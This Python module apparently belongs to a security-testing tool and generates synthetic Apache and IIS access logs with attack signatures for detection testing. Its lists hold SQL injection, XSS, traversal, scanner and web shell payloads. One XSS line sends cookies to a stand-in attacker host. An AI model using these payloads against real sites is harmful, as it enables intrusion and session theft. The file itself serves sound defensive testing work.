"""
Web Event Generator
===================
Generates web server access logs (Apache/Nginx/IIS) with realistic
traffic patterns including attack signatures: SQL injection, XSS,
directory traversal, and web shell activity.
"""

import random
import urllib.parse
from datetime import datetime
from typing import Any, Dict, List, Optional

from splunkforge.generators.base_generator import BaseEventGenerator, SecurityEvent
from splunkforge.utils import (
    random_internal_ip,
    random_external_ip,
    random_user_agent,
    random_hostname,
    now_utc,
    windows_event_time,
)

# Common URI paths on web applications
_BENIGN_PATHS = [
    "/", "/index.html", "/index.php", "/home", "/about",
    "/login", "/logout", "/dashboard", "/api/v1/users",
    "/api/v1/status", "/static/main.css", "/static/app.js",
    "/images/logo.png", "/favicon.ico", "/robots.txt",
    "/sitemap.xml", "/api/v2/data", "/search?q=report",
]

# Attack-oriented URI patterns
_SQLI_PATHS = [
    "/login?username=admin'--&password=x",
    "/search?q=' OR 1=1--",
    "/product?id=1 UNION SELECT NULL,NULL,NULL--",
    "/api/users?id=1; DROP TABLE users--",
    "/profile?user_id=1' AND SLEEP(5)--",
]

_XSS_PATHS = [
    "/search?q=<script>alert(1)</script>",
    "/comment?text=<img src=x onerror=alert(document.cookie)>",
    "/profile?name=\"><script>document.location='http://attacker.com/steal?c='+document.cookie</script>",
]

_TRAVERSAL_PATHS = [
    "/../../../etc/passwd",
    "/../../windows/system32/drivers/etc/hosts",
    "/images/../../../etc/shadow",
    "/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
    "/..%2F..%2F..%2Fetc%2Fpasswd",
]

_SCANNER_PATHS = [
    "/admin", "/admin/", "/wp-admin/", "/phpmyadmin/",
    "/.git/config", "/.env", "/backup.zip", "/config.php.bak",
    "/server-status", "/server-info", "/actuator/health",
    "/actuator/env", "/.aws/credentials", "/web.config",
    "/web.config.bak", "/etc/passwd", "/cgi-bin/test.cgi",
]

_WEBSHELL_PATHS = [
    "/uploads/shell.php?cmd=id",
    "/images/test.php?exec=whoami",
    "/backup/cmd.asp?q=dir+c:\\",
    "/tmp/webshell.jsp?command=cat+/etc/passwd",
]

# HTTP status code distributions for normal vs attack traffic
_NORMAL_STATUSES = [200, 200, 200, 200, 200, 200, 200, 301, 302, 304, 404, 403]
_ATTACK_STATUSES = [200, 400, 403, 404, 500]


class WebEventGenerator(BaseEventGenerator):
    """
    Generator for web server access log events.

    Produces Apache Combined Log Format entries and IIS W3C log entries,
    with support for realistic attack traffic patterns.
    """

    def generate_event(
        self,
        timestamp: Optional[datetime] = None,
        attack_type: Optional[str] = None,
        malicious: bool = False,
        **kwargs: Any,
    ) -> SecurityEvent:
        """
        Generate a web access log event.

        Args:
            timestamp: Event timestamp.
            attack_type: One of 'sqli', 'xss', 'traversal', 'scanner', 'webshell'.
            malicious: Flag as malicious.

        Returns:
            SecurityEvent with access_combined or iis sourcetype.
        """
        return self.generate_apache_log(
            timestamp=timestamp,
            attack_type=attack_type,
            malicious=malicious,
            **kwargs,
        )

    def generate_benign(self, timestamp: Optional[datetime] = None) -> SecurityEvent:
        """Generate a normal web request."""
        return self.generate_apache_log(timestamp=timestamp, malicious=False)

    def generate_apache_log(
        self,
        timestamp: Optional[datetime] = None,
        src_ip: Optional[str] = None,
        path: Optional[str] = None,
        method: Optional[str] = None,
        status_code: Optional[int] = None,
        user_agent: Optional[str] = None,
        attack_type: Optional[str] = None,
        malicious: bool = False,
        **kwargs: Any,
    ) -> SecurityEvent:
        """
        Generate an Apache Combined Log Format access log entry.

        Args:
            timestamp: Event timestamp.
            src_ip: Client IP address.
            path: URI path.
            method: HTTP method.
            status_code: HTTP response code.
            user_agent: User-Agent header.
            attack_type: Type of web attack to simulate.
            malicious: Flag as malicious.

        Returns:
            SecurityEvent with access_combined sourcetype.
        """
        ts = timestamp or now_utc()
        src = src_ip or (random_external_ip() if malicious else random_internal_ip())
        method = method or random.choice(["GET", "GET", "GET", "POST"])
        ua = user_agent or random_user_agent(suspicious=malicious)
        host = self.default_host

        # Choose URI path
        if path is None:
            if not malicious:
                path = random.choice(_BENIGN_PATHS)
            elif attack_type == "sqli":
                path = random.choice(_SQLI_PATHS)
            elif attack_type == "xss":
                path = random.choice(_XSS_PATHS)
            elif attack_type == "traversal":
                path = random.choice(_TRAVERSAL_PATHS)
            elif attack_type == "scanner":
                path = random.choice(_SCANNER_PATHS)
            elif attack_type == "webshell":
                path = random.choice(_WEBSHELL_PATHS)
            else:
                all_attack = _SQLI_PATHS + _XSS_PATHS + _TRAVERSAL_PATHS + _SCANNER_PATHS
                path = random.choice(all_attack)

        sc = status_code or random.choice(_NORMAL_STATUSES if not malicious else _ATTACK_STATUSES)
        bytes_sent = random.randint(100, 50000) if sc == 200 else random.randint(100, 5000)
        referer = f"https://{random.choice(['www.google.com', 'bing.com', '-', '-', '-'])}"

        # Detect attack signature in path
        detected_sig = None
        if "UNION" in path.upper() or "SELECT" in path.upper() or "1=1" in path:
            detected_sig = "SQL Injection"
        elif "<script>" in path.lower() or "onerror=" in path.lower():
            detected_sig = "XSS"
        elif "../" in path or "%2e%2e" in path.lower():
            detected_sig = "Directory Traversal"
        elif path.endswith((".php?cmd=", ".asp?q=", ".jsp?command=")):
            detected_sig = "Web Shell"

        data: Dict[str, Any] = {
            "clientip": src,
            "ident": "-",
            "auth": "-",
            "request": f"{method} {path} HTTP/1.1",
            "uri_path": path,
            "http_method": method,
            "status": sc,
            "bytes": bytes_sent,
            "referer": referer,
            "useragent": ua,
            "site": random.choice(["www.corp.local", "intranet.corp.local", "portal.corp.local"]),
        }

        if detected_sig:
            data["attack_signature"] = detected_sig

        # Build Apache log line format
        ts_str = ts.strftime("%d/%b/%Y:%H:%M:%S +0000")
        data["raw_log"] = (
            f'{src} - - [{ts_str}] "{method} {path} HTTP/1.1" '
            f'{sc} {bytes_sent} "{referer}" "{ua}"'
        )

        severity = "critical" if detected_sig in ("Web Shell", "SQL Injection") else (
            "high" if malicious else "informational"
        )

        return SecurityEvent(
            data=data,
            sourcetype="access_combined",
            host=host,
            index=self.default_index,
            timestamp=ts,
            severity=severity,
            malicious=malicious,
        )

    def generate_iis_log(
        self,
        timestamp: Optional[datetime] = None,
        src_ip: Optional[str] = None,
        path: Optional[str] = None,
        malicious: bool = False,
        **kwargs: Any,
    ) -> SecurityEvent:
        """
        Generate a Microsoft IIS W3C extended log entry.

        Args:
            timestamp: Event timestamp.
            src_ip: Client IP.
            path: Request path.
            malicious: Flag as malicious.

        Returns:
            SecurityEvent with iis sourcetype.
        """
        ts = timestamp or now_utc()
        src = src_ip or (random_external_ip() if malicious else random_internal_ip())
        uri = path or (random.choice(_SCANNER_PATHS) if malicious else random.choice(_BENIGN_PATHS))
        method = "GET" if malicious else random.choice(["GET", "POST", "GET"])
        sc = random.choice(_ATTACK_STATUSES if malicious else _NORMAL_STATUSES)
        host = self.default_host

        data: Dict[str, Any] = {
            "date": ts.strftime("%Y-%m-%d"),
            "time": ts.strftime("%H:%M:%S"),
            "s_sitename": "W3SVC1",
            "s_computername": host,
            "s_ip": random_internal_ip(),
            "cs_method": method,
            "cs_uri_stem": uri.split("?")[0],
            "cs_uri_query": uri.split("?")[1] if "?" in uri else "-",
            "s_port": 443,
            "cs_username": "-",
            "c_ip": src,
            "cs_useragent": random_user_agent(suspicious=malicious).replace(" ", "+"),
            "cs_referer": "-",
            "sc_status": sc,
            "sc_substatus": 0,
            "sc_win32_status": 0,
            "time_taken": random.randint(1, 10000),
        }

        return SecurityEvent(
            data=data,
            sourcetype="iis",
            host=host,
            index=self.default_index,
            timestamp=ts,
            severity="high" if malicious else "informational",
            malicious=malicious,
        )

    def generate_scanner_burst(
        self,
        src_ip: str,
        count: int = 100,
        start_time: Optional[datetime] = None,
    ) -> List[SecurityEvent]:
        """
        Generate a burst of scanner requests simulating automated recon.

        Args:
            src_ip: Scanner source IP.
            count: Number of scan requests.
            start_time: Start time for burst.

        Returns:
            List of SecurityEvents representing scanner activity.
        """
        from datetime import timedelta
        if start_time is None:
            start_time = now_utc()

        all_paths = _SCANNER_PATHS + _SQLI_PATHS[:2] + _TRAVERSAL_PATHS[:2]
        events: List[SecurityEvent] = []
        for i in range(count):
            ts = start_time + timedelta(milliseconds=i * random.uniform(100, 500))
            path = random.choice(all_paths)
            events.append(self.generate_apache_log(
                timestamp=ts,
                src_ip=src_ip,
                path=path,
                malicious=True,
                attack_type="scanner",
            ))
        return events
